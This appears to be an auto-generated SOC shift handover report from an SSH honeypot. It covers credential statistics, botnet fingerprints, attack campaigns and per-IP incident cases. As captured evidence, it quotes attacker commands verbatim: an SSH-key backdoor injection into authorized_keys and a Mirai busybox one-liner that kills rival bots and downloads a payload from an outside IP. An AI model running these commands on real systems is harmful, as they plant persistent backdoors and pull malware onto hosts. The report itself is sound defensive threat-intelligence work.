# 🛡 THIR · SOC Shift Handover Report

| Field | Value |
|---|---|
| **Report Date** | 2026-12-26 |
| **Generated At** | 2026-12-26T17:08:56Z |
| **Shift Time** | 17:08 UTC |
| **Honeypot Status** | ✅ HEALTHY |
| **Source** | Cowrie SSH Honeypot · Oracle Cloud HA · Port 2222 |

---

## 📊 Executive Summary

| Metric | Value |
|---|---|
| Total Sessions Captured | **462** |
| Confirmed Threats | **429** |
| False Positives Filtered | **33** (7.1%) |
| Unique Attacker IPs | **280** |
| Countries of Origin | **42** |
| High Severity Cases | **335** |
| Medium Severity Cases | **0** |
| Low Severity Cases | **127** |
| Malware Samples Analyzed | **9** HIGH · **26** MED · 0 empty upload attempt(s) |

---

## 🔑 Credential Intelligence

| Metric | Value |
|---|---|
| Total Auth Attempts | **3626** |
| Unique Credential Pairs | **2067** |
| Unique Usernames | **704** |
| Unique Passwords | **1439** |
| Successful Auth Pairs | **3541** |

**Top Usernames:**

| Username | Attempts |
|---|---|
| `root` | 1145 |
| `admin` | 148 |
| `ubuntu` | 121 |
| `user` | 60 |
| `test` | 51 |

**Top Passwords:**

| Password | Attempts |
|---|---|
| `123456` | 253 |
| `123` | 145 |
| `1234` | 73 |
| `12345678` | 48 |
| `1` | 45 |

**Top Credential Pairs:**

| Username | Password | Attempts |
|---|---|---|
| `root` | `` | 27 |
| `admin` | `vivo12345` | 18 |
| `admin` | `admin` | 16 |
| `test` | `test` | 14 |
| `admin` | `Admin@1234` | 12 |

**⚠️ Successful Auth Pairs (Priority — cross-reference with IR cases):**

| Username | Password | Source IP | Timestamp |
|---|---|---|---|
| `lago` | `lago` | `47.250.119.27` | 2026-12-26T02:55:42 |
| `lago` | `1fUmUfriCUMb` | `47.250.119.27` | 2026-12-26T02:55:43 |
| `getosindex` | `123` | `10.0.0.73` | 2026-12-26T03:02:00 |
| `getosindex` | `jpW2yiOZvjqo` | `10.0.0.73` | 2026-12-26T03:02:01 |
| `brain` | `brain123` | `10.0.0.73` | 2026-12-26T03:03:32 |
| `brain` | `A8tI9e5iTR85` | `10.0.0.73` | 2026-12-26T03:03:33 |
| `dave` | `123` | `10.0.0.73` | 2026-12-26T03:06:07 |
| `dave` | `intPAQq5Abko` | `10.0.0.73` | 2026-12-26T03:06:09 |
| `linuxacademy` | `123456` | `10.0.0.73` | 2026-12-26T03:10:02 |
| `linuxacademy` | `iUGIAAaV2ktr` | `10.0.0.73` | 2026-12-26T03:10:04 |
| `ociistst` | `ociistst` | `10.0.0.73` | 2026-12-26T03:11:20 |
| `ociistst` | `F751cDgt3dnu` | `10.0.0.73` | 2026-12-26T03:11:21 |
| `adv` | `123456` | `10.0.0.73` | 2026-12-26T03:14:05 |
| `adv` | `fBjRzLH2kz4c` | `10.0.0.73` | 2026-12-26T03:14:05 |
| `player` | `123` | `10.0.0.73` | 2026-12-26T03:20:46 |
| `player` | `6B2JbYKqttZX` | `10.0.0.73` | 2026-12-26T03:20:47 |
| `sage` | `sage123` | `165.154.202.254` | 2026-12-26T03:21:40 |
| `sage` | `cGGQ5RaRwnO4` | `165.154.202.254` | 2026-12-26T03:21:41 |
| `ab` | `123456` | `8.215.84.228` | 2026-12-26T03:22:44 |
| `ab` | `WspVXKzLGMg3` | `8.215.84.228` | 2026-12-26T03:22:46 |
_… 3521 more successful pair(s) in credentials.json_

---

## 🖥 SSH Fingerprint Intelligence

| Metric | Value |
|---|---|
| Total Sessions Parsed | **462** |
| Sessions with Fingerprint | **22** |
| Unique HASSH Fingerprints | **22** |

**Client Family Distribution:**

| Client Family | Sessions |
|---|---|
| Go SSH scanner | 173 |
| OpenSSH | 158 |
| libssh | 22 |
| Unknown | 4 |
| Nmap scanner | 1 |

**⚠️ Botnet/Scanner KEX Signatures Detected:**

| HASSH | Signature | Sessions | IPs |
|---|---|---|---|
| `f02b0c462905...` | libssh-based | 157 | 153 |
| `2ec37a7cc8da...` | Mirai/variant | 119 | 6 |
| `7d01d047ace6...` | Mirai/variant | 14 | 3 |
| `16443846184e...` | Generic scanner | 13 | 6 |
| `f555226df196...` | Mirai/variant | 11 | 5 |

**Top Fingerprints:**

| HASSH | Client | Sessions | IPs | Botnet Sig |
|---|---|---|---|---|
| `f02b0c462905...` | OpenSSH | 157 | 153 | libssh-based |
| `2ec37a7cc8da...` | Go SSH scanner | 119 | 6 | Mirai/variant |
| `7d01d047ace6...` | Go SSH scanner | 14 | 3 | Mirai/variant |
| `16443846184e...` | Go SSH scanner | 13 | 6 | Generic scanner |
| `f555226df196...` | libssh | 11 | 5 | Mirai/variant |
| `f1e5e9d24e5e...` | Go SSH scanner | 8 | 1 | Mirai/variant |
| `0a07365cc01f...` | Go SSH scanner | 5 | 2 | Generic scanner |
| `52c99fce46b6...` | Go SSH scanner | 4 | 4 | Mirai/variant |

---

## ⚔️ Attack Campaign Intelligence

| Metric | Value |
|---|---|
| Total Command Clusters | **129** |
| Campaign Clusters | **4** |
| Highest Severity | **HIGH** |

**Active Campaigns:**

| Campaign | Severity | Sessions | IPs | TTPs |
|---|---|---|---|---|
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 1 | 1 | `T1021.004, T1078, T1082, T1592` |
| **Mirai/IoT Botnet** | 🔴 HIGH | 1 | 1 | `T1105, T1083, T1140, T1489` |
| **Mirai/IoT Botnet** | 🔴 HIGH | 2 | 2 | `T1082, T1105, T1059.004` |
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 9 | 7 | `T1021.004, T1078, T1070, T1140` |

**🔴 HIGH · mdrfckr SSH Key Injection**

> Backdoor SSH key injection campaign. Wipes existing authorized_keys and injects attacker public key.

Representative commands:
```
cd ~; chattr -ia .ssh; lockr -ia .ssh
```
```
cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~
```
```
echo __SSHB_0__; cat /proc/loadavg; ec=$?; echo; echo __SSHE_0_${ec}__; echo __SSHB_1__; uptime; ec=$?; echo; echo __SSHE_1_${ec}__; echo __SSHB_2__; cat /proc/uptime; ec=$?; echo; echo __SSHE_2_${ec}__; echo __SSHB_3__; uname -a; ec=$?; echo; echo __SSHE_3_${ec}__; echo __SSHB_4__; uname -r; ec=$?; echo; echo __SSHE_4_${ec}__; echo __SSHB_5__; cat /proc/version; ec=$?; echo; echo __SSHE_5_${ec}__; echo __SSHB_6__; cat /proc/sys/kernel/osrelease; ec=$?; echo; echo __SSHE_6_${ec}__; echo __SSHB_7__; hostname
```
```
cat /proc/loadavg
```
```
uptime
```
Source IPs: `196.219.224.230`

**🔴 HIGH · Mirai/IoT Botnet**

> Mirai-family IoT botnet. Executes busybox payloads for DDoS bot recruitment.

Representative commands:
```
sh
```
```
enable
```
```
system
```
```
shell
```
```
busybox sh -c 'for p in mirai sora mozi hajime tsunami gafgyt yakuza owari josho ECCHI; do   killall -9 $p 2>/dev/null; done; for d in /tmp /var/run /dev/shm /var/tmp; do   ls $d 2>/dev/null | while read f; do     [ -x "$d/$f" ] && rm -f "$d/$f" 2>/dev/null;   done; done; cd /tmp || cd /var/run || cd /dev/shm || cd /; wget -q -O su9wyp.sh http://168.220.248.106:9087/payload/a6i3khk75wgf/su9wyp.sh 2>/dev/null || curl -s -o su9wyp.sh http://168.220.248.106:9087/payload/a6i3khk75wgf/su9wyp.sh 2>/dev/null; chmo
```
Source IPs: `178.128.50.177`

**🔴 HIGH · Mirai/IoT Botnet**

> Mirai-family IoT botnet. Executes busybox payloads for DDoS bot recruitment.

Representative commands:
```
echo SHELL_TEST
```
```
/bin/busybox TEST
```
```
cat /proc
```
```
./
```
Source IPs: `80.94.92.69`, `92.118.39.14`

---

## 🌐 ASN Cluster Intelligence

| Metric | Value |
|---|---|
| Total IPs Analysed | **280** |
| Unique ASNs | **91** |
| High-Risk ASNs | **79** |
| Anon Infrastructure ASNs | **0** |

**Top Attack ASNs:**

| ASN | Provider | IPs | Risk |
|---|---|---|---|
| `AS0` |  | 55 | HIGH |
| `AS45102` | Alibaba (US) Technology Co., Ltd. | 50 | HIGH |
| `AS37963` | Hangzhou Alibaba Advertising Co.,Ltd. | 13 | HIGH |
| `AS398324` | Censys, Inc. | 11 | HIGH |
| `AS14061` | DigitalOcean, LLC | 10 | HIGH |
| `AS132203` | Tencent Building, Kejizhongyi Avenue | 8 | HIGH |
| `AS45090` | Shenzhen Tencent Computer Systems Company Limited | 7 | HIGH |
| `AS63949` | Akamai Connected Cloud | 7 | HIGH |

---

---

## 🚨 Priority Cases — Immediate Attention (331)

> Cases with auth success, command execution, or file downloads.
> Each requires individual review. Never grouped.

### 🔴 HIGH · IR-29429710934c

| Field | Detail |
|---|---|
| **Source IP** | `47.250.119[.]27` |
| **First Seen** | 2026-12-26 02:55 |
| **Last Seen** | 2026-12-26 02:55 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-26 02:55:40` | `cowrie.session.connect` |
| `2026-12-26 02:55:40` | `cowrie.client.version` |
| `2026-12-26 02:55:40` | `cowrie.client.kex` |
| `2026-12-26 02:55:42` | `cowrie.login.success` |
| `2026-12-26 02:55:43` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `47.250.119[.]27` to AbuseIPDB if not already reported
- [ ] Block `47.250.119[.]27` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-a92652039056

| Field | Detail |
|---|---|
| **Source IP** | `165.154.202[.]254` |
| **First Seen** | 2026-12-26 03:21 |
| **Last Seen** | 2026-12-26 03:21 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-26 03:21:40` | `cowrie.session.connect` |
| `2026-12-26 03:21:40` | `cowrie.client.version` |
| `2026-12-26 03:21:40` | `cowrie.client.kex` |
| `2026-12-26 03:21:40` | `cowrie.login.success` |
| `2026-12-26 03:21:41` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `165.154.202[.]254` to AbuseIPDB if not already reported
- [ ] Block `165.154.202[.]254` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-8d6d21c96e82

| Field | Detail |
|---|---|
| **Source IP** | `8.215.84[.]228` |
| **First Seen** | 2026-12-26 03:22 |
| **Last Seen** | 2026-12-26 03:22 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-26 03:22:42` | `cowrie.session.connect` |
| `2026-12-26 03:22:42` | `cowrie.client.version` |
| `2026-12-26 03:22:42` | `cowrie.client.kex` |
| `2026-12-26 03:22:44` | `cowrie.login.success` |
| `2026-12-26 03:22:46` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `8.215.84[.]228` to AbuseIPDB if not already reported
- [ ] Block `8.215.84[.]228` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-d5fd8d2b4644

| Field | Detail |
|---|---|
| **Source IP** | `38.242.247[.]142` |
| **First Seen** | 2026-12-26 03:27 |
| **Last Seen** | 2026-12-26 03:27 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-26 03:27:14` | `cowrie.session.connect` |
| `2026-12-26 03:27:14` | `cowrie.client.version` |
| `2026-12-26 03:27:14` | `cowrie.client.kex` |
| `2026-12-26 03:27:15` | `cowrie.login.success` |
| `2026-12-26 03:27:16` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `38.242.247[.]142` to AbuseIPDB if not already reported
- [ ] Block `38.242.247[.]142` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-1219b3373b46

| Field | Detail |
|---|---|
| **Source IP** | `160.251.202[.]50` |
| **First Seen** | 2026-12-26 03:28 |
| **Last Seen** | 2026-12-26 03:28 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-26 03:28:05` | `cowrie.session.connect` |
| `2026-12-26 03:28:05` | `cowrie.client.version` |
| `2026-12-26 03:28:05` | `cowrie.client.kex` |
| `2026-12-26 03:28:06` | `cowrie.login.success` |
| `2026-12-26 03:28:07` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `160.251.202[.]50` to AbuseIPDB if not already reported
- [ ] Block `160.251.202[.]50` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-7024a496563d

| Field | Detail |
|---|---|
| **Source IP** | `152.53.248[.]137` |
| **First Seen** | 2026-12-26 03:28 |
| **Last Seen** | 2026-12-26 03:28 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-26 03:28:46` | `cowrie.session.connect` |
| `2026-12-26 03:28:46` | `cowrie.client.version` |
| `2026-12-26 03:28:46` | `cowrie.client.kex` |
| `2026-12-26 03:28:47` | `cowrie.login.success` |
| `2026-12-26 03:28:48` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `152.53.248[.]137` to AbuseIPDB if not already reported
- [ ] Block `152.53.248[.]137` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-c173dfceb905

| Field | Detail |
|---|---|
| **Source IP** | `121.41.222[.]221` |
| **First Seen** | 2026-12-26 03:30 |
| **Last Seen** | 2026-12-26 03:30 |
| **Session Duration** | 6s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-26 03:30:46` | `cowrie.session.connect` |
| `2026-12-26 03:30:46` | `cowrie.client.version` |
| `2026-12-26 03:30:46` | `cowrie.client.kex` |
| `2026-12-26 03:30:49` | `cowrie.login.success` |
| `2026-12-26 03:30:53` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `121.41.222[.]221` to AbuseIPDB if not already reported
- [ ] Block `121.41.222[.]221` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-075e6f6d8c0f

| Field | Detail |
|---|---|
| **Source IP** | `50.6.20[.]133` |
| **First Seen** | 2026-12-26 03:31 |
| **Last Seen** | 2026-12-26 03:31 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-26 03:31:13` | `cowrie.session.connect` |
| `2026-12-26 03:31:13` | `cowrie.client.version` |
| `2026-12-26 03:31:13` | `cowrie.client.kex` |
| `2026-12-26 03:31:14` | `cowrie.login.success` |
| `2026-12-26 03:31:14` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `50.6.20[.]133` to AbuseIPDB if not already reported
- [ ] Block `50.6.20[.]133` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-69abb4b60cc8

| Field | Detail |
|---|---|
| **Source IP** | `2.57.122[.]209` |
| **First Seen** | 2026-12-26 03:32 |
| **Last Seen** | 2026-12-26 03:32 |
| **Session Duration** | 11s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_8cecec32a958c9c299cd3397f67a45c3_small_control'"'"' '"'"'check_8cecec32a958c9c299cd3397f67a45c3'"'"'', printf '\n%s|%s\n' 'check_8cecec32a958c9c299cd3397f67a45c3_small_control' 'check_8cecec32a958c9c299cd3397f67a45c3', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_8cecec32a958c9c299cd3397f67a45c3_small_math'"'"' "$((185*16+90))"', (185*16+90, printf '\n%s|%s\n' 'check_8cecec32a958c9c299cd3397f67a45c3_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-26 03:32:46` | `cowrie.session.connect` |
| `2026-12-26 03:32:47` | `cowrie.client.version` |
| `2026-12-26 03:32:47` | `cowrie.client.kex` |
| `2026-12-26 03:32:50` | `cowrie.login.success` |
| `2026-12-26 03:32:52` | `cowrie.client.size` |
| `2026-12-26 03:32:53` | `cowrie.session.params` |
| `2026-12-26 03:32:54` | `cowrie.command.input` |
| `2026-12-26 03:32:54` | `cowrie.command.input` |
| `2026-12-26 03:32:54` | `cowrie.command.input` |
| `2026-12-26 03:32:54` | `cowrie.command.input` |
| `2026-12-26 03:32:54` | `cowrie.command.input` |
| `2026-12-26 03:32:54` | `cowrie.command.input` |
| `2026-12-26 03:32:54` | `cowrie.command.input` |
| `2026-12-26 03:32:54` | `cowrie.command.input` |
| `2026-12-26 03:32:54` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `2.57.122[.]209` to AbuseIPDB if not already reported
- [ ] Block `2.57.122[.]209` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-bcedd2a66ec1

| Field | Detail |
|---|---|
| **Source IP** | `2.57.122[.]209` |
| **First Seen** | 2026-12-26 03:35 |
| **Last Seen** | 2026-12-26 03:35 |
| **Session Duration** | 12s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_b90552e7c3e3b4bac1d66b09dfba75f1_small_control'"'"' '"'"'check_b90552e7c3e3b4bac1d66b09dfba75f1'"'"'', printf '\n%s|%s\n' 'check_b90552e7c3e3b4bac1d66b09dfba75f1_small_control' 'check_b90552e7c3e3b4bac1d66b09dfba75f1', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_b90552e7c3e3b4bac1d66b09dfba75f1_small_math'"'"' "$((507*413+30))"', (507*413+30, printf '\n%s|%s\n' 'check_b90552e7c3e3b4bac1d66b09dfba75f1_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-26 03:35:19` | `cowrie.session.connect` |
| `2026-12-26 03:35:20` | `cowrie.client.version` |
| `2026-12-26 03:35:20` | `cowrie.client.kex` |
| `2026-12-26 03:35:23` | `cowrie.login.success` |
| `2026-12-26 03:35:26` | `cowrie.client.size` |
| `2026-12-26 03:35:27` | `cowrie.session.params` |
| `2026-12-26 03:35:28` | `cowrie.command.input` |
| `2026-12-26 03:35:28` | `cowrie.command.input` |
| `2026-12-26 03:35:28` | `cowrie.command.input` |
| `2026-12-26 03:35:28` | `cowrie.command.input` |
| `2026-12-26 03:35:28` | `cowrie.command.input` |
| `2026-12-26 03:35:28` | `cowrie.command.input` |
| `2026-12-26 03:35:28` | `cowrie.command.input` |
| `2026-12-26 03:35:28` | `cowrie.command.input` |
| `2026-12-26 03:35:28` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `2.57.122[.]209` to AbuseIPDB if not already reported
- [ ] Block `2.57.122[.]209` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-ce43527b3c70

| Field | Detail |
|---|---|
| **Source IP** | `2.57.122[.]209` |
| **First Seen** | 2026-12-26 03:37 |
| **Last Seen** | 2026-12-26 03:37 |
| **Session Duration** | 10s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_1a36a159869799341e4c30d069f22b20_small_control'"'"' '"'"'check_1a36a159869799341e4c30d069f22b20'"'"'', printf '\n%s|%s\n' 'check_1a36a159869799341e4c30d069f22b20_small_control' 'check_1a36a159869799341e4c30d069f22b20', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_1a36a159869799341e4c30d069f22b20_small_math'"'"' "$((729*675+18))"', (729*675+18, printf '\n%s|%s\n' 'check_1a36a159869799341e4c30d069f22b20_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-26 03:37:44` | `cowrie.session.connect` |
| `2026-12-26 03:37:44` | `cowrie.client.version` |
| `2026-12-26 03:37:44` | `cowrie.client.kex` |
| `2026-12-26 03:37:49` | `cowrie.login.success` |
| `2026-12-26 03:37:51` | `cowrie.client.size` |
| `2026-12-26 03:37:52` | `cowrie.session.params` |
| `2026-12-26 03:37:52` | `cowrie.command.input` |
| `2026-12-26 03:37:52` | `cowrie.command.input` |
| `2026-12-26 03:37:52` | `cowrie.command.input` |
| `2026-12-26 03:37:52` | `cowrie.command.input` |
| `2026-12-26 03:37:52` | `cowrie.command.input` |
| `2026-12-26 03:37:52` | `cowrie.command.input` |
| `2026-12-26 03:37:52` | `cowrie.command.input` |
| `2026-12-26 03:37:52` | `cowrie.command.input` |
| `2026-12-26 03:37:52` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `2.57.122[.]209` to AbuseIPDB if not already reported
- [ ] Block `2.57.122[.]209` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-7bc436fce1d2

| Field | Detail |
|---|---|
| **Source IP** | `2.57.122[.]209` |
| **First Seen** | 2026-12-26 03:40 |
| **Last Seen** | 2026-12-26 03:40 |
| **Session Duration** | 12s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_4b7a10905eb50d619d6c4bc259f3c54f_small_control'"'"' '"'"'check_4b7a10905eb50d619d6c4bc259f3c54f'"'"'', printf '\n%s|%s\n' 'check_4b7a10905eb50d619d6c4bc259f3c54f_small_control' 'check_4b7a10905eb50d619d6c4bc259f3c54f', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_4b7a10905eb50d619d6c4bc259f3c54f_small_math'"'"' "$((380*277+20))"', (380*277+20, printf '\n%s|%s\n' 'check_4b7a10905eb50d619d6c4bc259f3c54f_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-26 03:40:05` | `cowrie.session.connect` |
| `2026-12-26 03:40:05` | `cowrie.client.version` |
| `2026-12-26 03:40:05` | `cowrie.client.kex` |
| `2026-12-26 03:40:09` | `cowrie.login.success` |
| `2026-12-26 03:40:12` | `cowrie.client.size` |
| `2026-12-26 03:40:13` | `cowrie.session.params` |
| `2026-12-26 03:40:14` | `cowrie.command.input` |
| `2026-12-26 03:40:14` | `cowrie.command.input` |
| `2026-12-26 03:40:14` | `cowrie.command.input` |
| `2026-12-26 03:40:14` | `cowrie.command.input` |
| `2026-12-26 03:40:14` | `cowrie.command.input` |
| `2026-12-26 03:40:14` | `cowrie.command.input` |
| `2026-12-26 03:40:14` | `cowrie.command.input` |
| `2026-12-26 03:40:14` | `cowrie.command.input` |
| `2026-12-26 03:40:14` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `2.57.122[.]209` to AbuseIPDB if not already reported
- [ ] Block `2.57.122[.]209` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-005d4f209535

| Field | Detail |
|---|---|
| **Source IP** | `47.236.126[.]252` |
| **First Seen** | 2026-12-26 03:41 |
| **Last Seen** | 2026-12-26 03:41 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-26 03:41:33` | `cowrie.session.connect` |
| `2026-12-26 03:41:33` | `cowrie.client.version` |
| `2026-12-26 03:41:33` | `cowrie.client.kex` |
| `2026-12-26 03:41:35` | `cowrie.login.success` |
| `2026-12-26 03:41:36` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `47.236.126[.]252` to AbuseIPDB if not already reported
- [ ] Block `47.236.126[.]252` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-34cfb1b604b5

| Field | Detail |
|---|---|
| **Source IP** | `2.57.122[.]209` |
| **First Seen** | 2026-12-26 03:42 |
| **Last Seen** | 2026-12-26 03:42 |
| **Session Duration** | 11s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_c3262ff21d058681a04a02326cd93531_small_control'"'"' '"'"'check_c3262ff21d058681a04a02326cd93531'"'"'', printf '\n%s|%s\n' 'check_c3262ff21d058681a04a02326cd93531_small_control' 'check_c3262ff21d058681a04a02326cd93531', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_c3262ff21d058681a04a02326cd93531_small_math'"'"' "$((109*383+4))"', (109*383+4, printf '\n%s|%s\n' 'check_c3262ff21d058681a04a02326cd93531_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-26 03:42:36` | `cowrie.session.connect` |
| `2026-12-26 03:42:36` | `cowrie.client.version` |
| `2026-12-26 03:42:36` | `cowrie.client.kex` |
| `2026-12-26 03:42:40` | `cowrie.login.success` |
| `2026-12-26 03:42:42` | `cowrie.client.size` |
| `2026-12-26 03:42:43` | `cowrie.session.params` |
| `2026-12-26 03:42:44` | `cowrie.command.input` |
| `2026-12-26 03:42:44` | `cowrie.command.input` |
| `2026-12-26 03:42:44` | `cowrie.command.input` |
| `2026-12-26 03:42:44` | `cowrie.command.input` |
| `2026-12-26 03:42:44` | `cowrie.command.input` |
| `2026-12-26 03:42:44` | `cowrie.command.input` |
| `2026-12-26 03:42:44` | `cowrie.command.input` |
| `2026-12-26 03:42:45` | `cowrie.command.input` |
| `2026-12-26 03:42:45` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `2.57.122[.]209` to AbuseIPDB if not already reported
- [ ] Block `2.57.122[.]209` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-b5c79c62b0f1

| Field | Detail |
|---|---|
| **Source IP** | `47.238.234[.]93` |
| **First Seen** | 2026-12-26 03:44 |
| **Last Seen** | 2026-12-26 03:44 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-26 03:44:46` | `cowrie.session.connect` |
| `2026-12-26 03:44:46` | `cowrie.client.version` |
| `2026-12-26 03:44:47` | `cowrie.client.kex` |
| `2026-12-26 03:44:48` | `cowrie.login.success` |
| `2026-12-26 03:44:49` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `47.238.234[.]93` to AbuseIPDB if not already reported
- [ ] Block `47.238.234[.]93` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-25a31661f77c

| Field | Detail |
|---|---|
| **Source IP** | `2.57.122[.]209` |
| **First Seen** | 2026-12-26 03:47 |
| **Last Seen** | 2026-12-26 03:47 |
| **Session Duration** | 15s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
